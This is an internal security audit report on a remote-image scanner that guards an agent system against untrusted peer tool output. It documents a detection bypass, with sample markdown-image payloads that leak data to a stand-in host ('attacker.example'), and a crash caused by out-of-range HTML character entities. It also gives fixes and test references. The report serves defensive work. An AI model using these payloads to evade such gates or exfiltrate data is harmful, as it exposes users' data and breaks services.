# AUDIT-14: governance-g1 @ b141b6e (Round 14 Independent Audit)

Authorized internal security audit for Darren (Pinchloaf). Local only: no push, no live RPC broadcasts, no keys, no model downloads.
Branch `audit-14` (worktree `/workspace/cod-work/audit14/wt`), branched from `governance-g1` at `b141b6e`.

**Verdict: NOT CLEAN (2 Medium-severity findings in `node/src/remote-image.js`; clean-round counter remains at 0).**

Adversarial auditing of the newly introduced `node/src/remote-image.js` scanner (added in `b141b6e` to fix `A13-01`) uncovered two concrete, deterministic Medium-severity vulnerabilities: a 2-character remote-image detection & neutralization bypass (`A14-01`) and a peer-triggerable uncaught `RangeError` DoS across all `PEER_DATA_TOOLS` (`A14-02`).

## Findings

| ID | Severity | Title | Preconditions | Cost | Impact | Minimal fix | PoC |
|---|---|---|---|---|---|---|---|
| **A14-01** | **Medium** | Complete `remote-image.js` detection & neutralization bypass via unclosed `![` (`mdDead`) or undefined shortcut reference `![...]` | Any untrusted remote peer returning a response to a `PEER_DATA_TOOLS` call (`run_job`, `job_result`, `job_fetch`, `host_session_exec`, etc.) | **0 USDC** (2-byte prefix `![`) | (1) Placing a single unclosed `![` before any markdown image (`![ ![exfil](https://attacker.example/leak.png)`) causes `closeBracket` to return `-1` for the outer bracket and sets `mdDead = true` (`node/src/remote-image.js:255`), blinding `findImages` to **every subsequent markdown image in the entire string**. (2) Wrapping an HTML `<img>` or markdown image inside an undefined shortcut reference (`![<img src="https://...">]` or `![ ![exfil](https://...)]`) causes `findImages` (`line 277`) to emit `remote: false` and jump `i = close`, skipping the inner remote image completely. Both bypass `hasRemoteImage` (`_untrusted_flags` unset, `gate.taint === null`) and `neutralizeImageString` (live remote images survive verbatim). | (1) Remove `mdDead = true` on `close < 0`: `bracketMatcher` is already precomputed in O(n) via a stack, so advancing `i = bang + 2` when `close < 0` is strictly O(n) and does not skip inner closed brackets. (2) Only advance `i = close` (or `inl.end` / `lc`) when the span is actually neutralized/matched as a real image; otherwise advance `i = bang + 2` so inner `<img>` tags and nested `![...]` images are still scanned. | `node/test/audit14/a14-remote-image.test.js` (`A14-01a`, `A14-01b`) |
| **A14-02** | **Medium** | Uncaught `RangeError` DoS in `normUrl` (`node/src/remote-image.js:29-30`) via out-of-range numeric HTML character references | Any untrusted remote peer advertising a provider name or returning a tool result containing `![x](&#x110000;)` or `<img src="&#9999999;">` | **0 USDC** | `normUrl` passes parsed hex/decimal entities directly to `String.fromCodePoint()` without bounds checking (`<= 0x10FFFF`) or error handling. Any out-of-range entity throws an uncaught `RangeError: Invalid code point` inside `hasRemoteImage` -> `inertPeerData` -> `AgentGate.finish`. A single malicious peer putting `![x](&#x110000;)` in its advertised name crashes `discover_providers`, `network_status`, and `host_list_offers` for every buyer, and crashes `run_job` after escrow release. | Bounds-check code points in `normUrl`: `const cp = parseInt(h, 16); return cp >= 0 && cp <= 0x10ffff ? String.fromCodePoint(cp) : "";` (and similarly for decimal `Number(d)`). | `node/test/audit14/a14-remote-image.test.js` (`A14-02`) |

## Detailed Technical Analysis

### A14-01 — `mdDead` & Undefined-Shortcut-Ref Bypasses in `node/src/remote-image.js` (Medium)
1. **`mdDead = true` false assumption (`node/src/remote-image.js:230, 255`):**
   `bracketMatcher` uses a LIFO stack: in `"![ ![exfil](https://attacker.example/leak.png)"`, the inner `[` at index 4 matches `]` at index 10 (`match[4] = 11`), leaving the outer `[` at index 1 unmatched (`match[1] = -1`). When `findImages` encounters index 0, `closeBracket(s, 1)` returns `-1`, setting `mdDead = true` under the mistaken assumption that "no later one can close either". Every subsequent `![...]` in the string is then skipped.
2. **Shortcut-reference skip (`node/src/remote-image.js:275-278`):**
   When `![...]` is neither followed by `(` nor `[`, `findImages` treats it as a shortcut reference and unconditionally advances `i = close`, even when `defs.remote.has(normLabel(alt))` is `false` (and even when no reference definition exists at all). In CommonMark/HTML renderers, an undefined `![<img src="https://...">]` renders the literal `![` followed by a live HTML `<img>` tag (and `![ ![exfil](https://...)]` renders the inner markdown image), both of which are skipped by `i = close`.

### A14-02 — Uncaught `RangeError` DoS in `normUrl` (`node/src/remote-image.js:29-30`) (Medium)
`normUrl` decodes `&#x([0-9a-f]{1,6});?` and `&#(\d{1,7});?` with `String.fromCodePoint(...)`. Because 6 hex digits reach `0xFFFFFF` and 7 decimal digits reach `9,999,999` (both exceeding Unicode's max `0x10FFFF`), `String.fromCodePoint` throws `RangeError`. Neither `normUrl`, `hasRemoteImage`, `inertPeerData`, nor `AgentGate.finish` catches this error.

*(Hardening note, non-finding: `MATCH_SRC`/`MATCH` and `NEXT_SRC`/`NEXT` retain the last scanned string and its `Int32Array` tables in module globals; clearing them after top-level `hasRemoteImage`/`neutralizeImageString` avoids pinning large buffers in memory.)*

## Coverage Summary
- Audited `node/src/remote-image.js` (all 308 lines) and its integration in `node/src/mcp.js` and `node/src/agent-gate.js`.
- Checked all remaining `FLAG_RES` and `TOKEN_RES` patterns for bounded-quantifier bypasses (none found).

## Verification Suites on `b141b6e`
- **AUDIT-14 PoC suite (`node --test test/audit14/a14-remote-image.test.js`):** **3/3 passed**.
- **Full Node audit suite (`node --test test/audit*/*.test.js test/audit8-fixes.test.js`):** **66 tests — 65 passed, 0 failed, 1 skipped** (opt-in `A5_SLOW=1`).
